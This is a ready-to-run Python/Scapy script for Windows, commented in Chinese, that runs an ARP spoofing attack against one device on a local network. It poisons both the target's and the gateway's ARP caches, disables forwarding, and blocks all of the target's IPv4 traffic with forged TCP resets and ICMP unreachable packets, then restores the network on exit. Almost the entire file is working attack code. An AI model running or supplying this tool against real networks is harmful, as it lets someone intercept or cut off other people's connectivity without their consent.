from scapy.all import ARP, sendp, Ether, sniff, IP, ICMP, TCP, UDP, IPv6, get_if_hwaddr, conf, get_if_list
import time
import sys
import subprocess
import threading
import ctypes

# ========== 核心配置（务必核对！） ==========
TARGET_IP = "192.168.1.223"       # 测试机（手机）IP
TARGET_MAC = "26:3c:ed:cb:c7:5a" # 测试机MAC（冒号分隔，必填对）
GATEWAY_IP = "192.168.1.1"       # 网关/路由器IP
GATEWAY_MAC = "5c:b0:0a:89:73:ad"# 网关MAC（冒号分隔）
# 脚本启动会打印网卡列表，对照修改成你的真实无线网卡名
IFACE = "WLAN"                   
ATTACKER_MAC = get_if_hwaddr(IFACE) # 自动获取你的网卡MAC
# ===============================================

def is_admin():
    """Windows管理员权限检查"""
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

def get_real_iface_name():
    """打印所有可用网卡名，帮助你核对"""
    print("📌 你的电脑可用网卡名列表：")
    for idx, iface in enumerate(get_if_list()):
        print(f"   {idx+1}. {iface}")
    print(f"⚠️  当前配置的网卡名：{IFACE}，请确认是否在列表中！\n")

def disable_all_forwarding():
    """彻底关闭转发（仅临时，停止后会恢复）"""
    print("🔧 临时关闭流量转发...")
    try:
        subprocess.run(["netsh", "interface", "ipv4", "set", "interface", IFACE, "forwarding=disabled"], check=True, creationflags=0x08000000)
        subprocess.run(["netsh", "interface", "ipv6", "set", "interface", IFACE, "forwarding=disabled"], check=True, creationflags=0x08000000)
        subprocess.run(["sc", "config", "SharedAccess", "start=", "disabled"], check=True, creationflags=0x08000000)
        subprocess.run(["net", "stop", "SharedAccess", "/y"], stdout=subprocess.PIPE, stderr=subprocess.PIPE, creationflags=0x08000000)
        print("✅ 转发已临时关闭")
    except Exception as e:
        print(f"⚠️  关闭转发失败: {str(e)[:50]}", file=sys.stderr)

def restore_forwarding():
    """恢复自身转发设置"""
    print("🔧 恢复自身网络转发设置...")
    try:
        subprocess.run(["netsh", "interface", "ipv4", "set", "interface", IFACE, "forwarding=enabled"], check=True, creationflags=0x08000000)
        subprocess.run(["netsh", "interface", "ipv6", "set", "interface", IFACE, "forwarding=enabled"], check=True, creationflags=0x08000000)
        subprocess.run(["sc", "config", "SharedAccess", "start=", "auto"], check=True, creationflags=0x08000000)
        subprocess.run(["net", "start", "SharedAccess"], stdout=subprocess.PIPE, stderr=subprocess.PIPE, creationflags=0x08000000)
        subprocess.run(["netsh", "advfirewall", "set", "allprofiles", "state", "on"], check=True, creationflags=0x08000000)
        print("✅ 自身转发设置已恢复")
    except Exception as e:
        print(f"⚠️  恢复转发失败: {str(e)[:50]}", file=sys.stderr)

def arp_spoof_high_freq():
    """高频ARP欺骗（0.3秒/次）- 仅IPv4，稳定无报错"""
    # 先发送ARP广播请求，强制测试机生成对你的ARP条目
    arp_request = ARP(op=1, pdst=TARGET_IP, hwdst="ff:ff:ff:ff:ff:ff")
    sendp(Ether(dst="ff:ff:ff:ff:ff:ff")/arp_request, iface=IFACE, verbose=0)
    
    # 构造ARP欺骗包：欺骗测试机（网关MAC是你的MAC）
    spoof_target = ARP(op=2, pdst=TARGET_IP, hwdst=TARGET_MAC, psrc=GATEWAY_IP, hwsrc=ATTACKER_MAC)
    spoof_target_eth = Ether(dst=TARGET_MAC) / spoof_target
    # 构造ARP欺骗包：欺骗网关（测试机MAC是你的MAC）
    spoof_gateway = ARP(op=2, pdst=GATEWAY_IP, hwdst=GATEWAY_MAC, psrc=TARGET_IP, hwsrc=ATTACKER_MAC)
    spoof_gateway_eth = Ether(dst=GATEWAY_MAC) / spoof_gateway

    print(f"🔄 启动IPv4 ARP欺骗（0.3秒/次）...")
    try:
        while True:
            sendp(spoof_target_eth, iface=IFACE, verbose=0)
            sendp(spoof_gateway_eth, iface=IFACE, verbose=0)
            time.sleep(0.3)
    except Exception as e:
        print(f"⚠️ ARP欺骗异常: {str(e)[:50]}", file=sys.stderr)

def send_icmp_error_safe(packet, error_type=3, error_code=1):
    """修复版ICMP错误包"""
    try:
        if IP not in packet or Ether not in packet:
            return False
        ip_payload = packet[IP].payload if packet[IP].payload else b""
        ip_layer = IP(src=packet[IP].dst, dst=packet[IP].src, ttl=64)
        icmp_layer = ICMP(type=error_type, code=error_code) / ip_payload[:8]
        ether_layer = Ether(src=packet[Ether].dst, dst=packet[Ether].src)
        error_pkt = ether_layer / ip_layer / icmp_layer
        sendp(error_pkt, iface=IFACE, verbose=0)
        return True
    except:
        return False

def send_tcp_rst_safe(packet):
    """修复版TCP RST"""
    try:
        if IP not in packet or TCP not in packet or Ether not in packet:
            return False
        ip_layer = IP(src=packet[IP].dst, dst=packet[IP].src, ttl=64)
        tcp_layer = TCP(sport=packet[TCP].dport, dport=packet[TCP].sport, seq=packet[TCP].ack, ack=packet[TCP].seq+1, flags=0x04)
        ether_layer = Ether(src=packet[Ether].dst, dst=packet[Ether].src)
        rst_pkt = ether_layer / ip_layer / tcp_layer
        sendp(rst_pkt, iface=IFACE, verbose=0)
        return True
    except:
        return False

def handle_all_traffic(packet):
    """全流量阻断（仅IPv4，拦截测试机所有流量）"""
    # 丢弃IPv6流量（不报错，仅忽略）
    if IPv6 in packet:
        print(f"🚫 丢弃测试机IPv6流量: {packet[IPv6].src} → {packet[IPv6].dst}")
        return
    # 拦截IPv4流量
    if IP in packet:
        # 测试机出站流量
        if packet[IP].src == TARGET_IP:
            send_icmp_error_safe(packet, 3, 1)  # ICMP目标不可达
            if TCP in packet: send_tcp_rst_safe(packet)  # TCP重置
            if UDP in packet: send_icmp_error_safe(packet, 3, 3)  # UDP端口不可达
            print(f"🚫 阻断测试机出站: {packet[IP].src} → {packet[IP].dst}")
        # 测试机入站流量
        elif packet[IP].dst == TARGET_IP:
            send_icmp_error_safe(packet, 3, 3)
            if TCP in packet: send_tcp_rst_safe(packet)
            print(f"🚫 阻断测试机入站: {packet[IP].src} → {packet[IP].dst}")

def restore_arp_and_network():
    """停止后：恢复ARP缓存+自身网络"""
    print("\n🛑 停止欺骗，开始恢复网络...")
    # 1. 恢复测试机+网关ARP缓存（发送5次正确ARP包）
    restore_target = ARP(op=2, pdst=TARGET_IP, hwdst=TARGET_MAC, psrc=GATEWAY_IP, hwsrc=GATEWAY_MAC)
    restore_gateway = ARP(op=2, pdst=GATEWAY_IP, hwdst=GATEWAY_MAC, psrc=TARGET_IP, hwsrc=TARGET_MAC)
    for _ in range(5):
        sendp(Ether(dst=TARGET_MAC)/restore_target, iface=IFACE, verbose=0)
        sendp(Ether(dst=GATEWAY_MAC)/restore_gateway, iface=IFACE, verbose=0)
        time.sleep(0.3)
    print("✅ ARP缓存已恢复")

    # 2. 关闭网卡混杂模式
    try:
        conf.iface = IFACE
        conf.promisc = False
        print("✅ 网卡混杂模式已关闭")
    except Exception as e:
        print(f"⚠️  关闭混杂模式失败: {str(e)[:50]}", file=sys.stderr)

    # 3. 恢复自身转发/防火墙/ICS
    restore_forwarding()

    # 4. 清空自身ARP缓存
    try:
        subprocess.run(["arp", "-d", "*"], check=True, creationflags=0x08000000)
        print("✅ 自身ARP缓存已清空")
    except Exception as e:
        print(f"⚠️  清空ARP缓存失败: {str(e)[:50]}", file=sys.stderr)

    print("\n🎉 所有设置已恢复，网络正常！")

if __name__ == "__main__":
    # 权限检查
    if not is_admin():
        print("❌ 必须以【管理员身份】运行！右键终端→管理员身份", file=sys.stderr)
        sys.exit(1)

    # 打印网卡列表，帮助核对
    get_real_iface_name()

    print(f"🔴 启动ARP欺骗脚本（阻断测试机IPv4流量）")
    print(f"📌 测试机: {TARGET_IP}({TARGET_MAC}) | 网关: {GATEWAY_IP}({GATEWAY_MAC}) | 你的MAC: {ATTACKER_MAC}")
    print(f"💡 按Ctrl+C停止，自动恢复网络！\n")

    # 第一步：临时关闭转发
    disable_all_forwarding()

    # 第二步：启动ARP欺骗线程
    arp_thread = threading.Thread(target=arp_spoof_high_freq, daemon=True)
    arp_thread.start()
    time.sleep(1)  # 等待欺骗线程启动

    # 第三步：启动流量拦截（主线程）
    try:
        sniff(
            iface=IFACE,
            prn=handle_all_traffic,
            store=0,
            promisc=True,
            # 关键修复：移除ip6过滤，只保留测试机的IPv4流量过滤，避免语法错误
            filter=f"ip host {TARGET_IP}"
        )
    except KeyboardInterrupt:
        restore_arp_and_network()
    except Exception as e:
        restore_arp_and_network()
        print(f"❌ 脚本异常: {str(e)[:100]}", file=sys.stderr)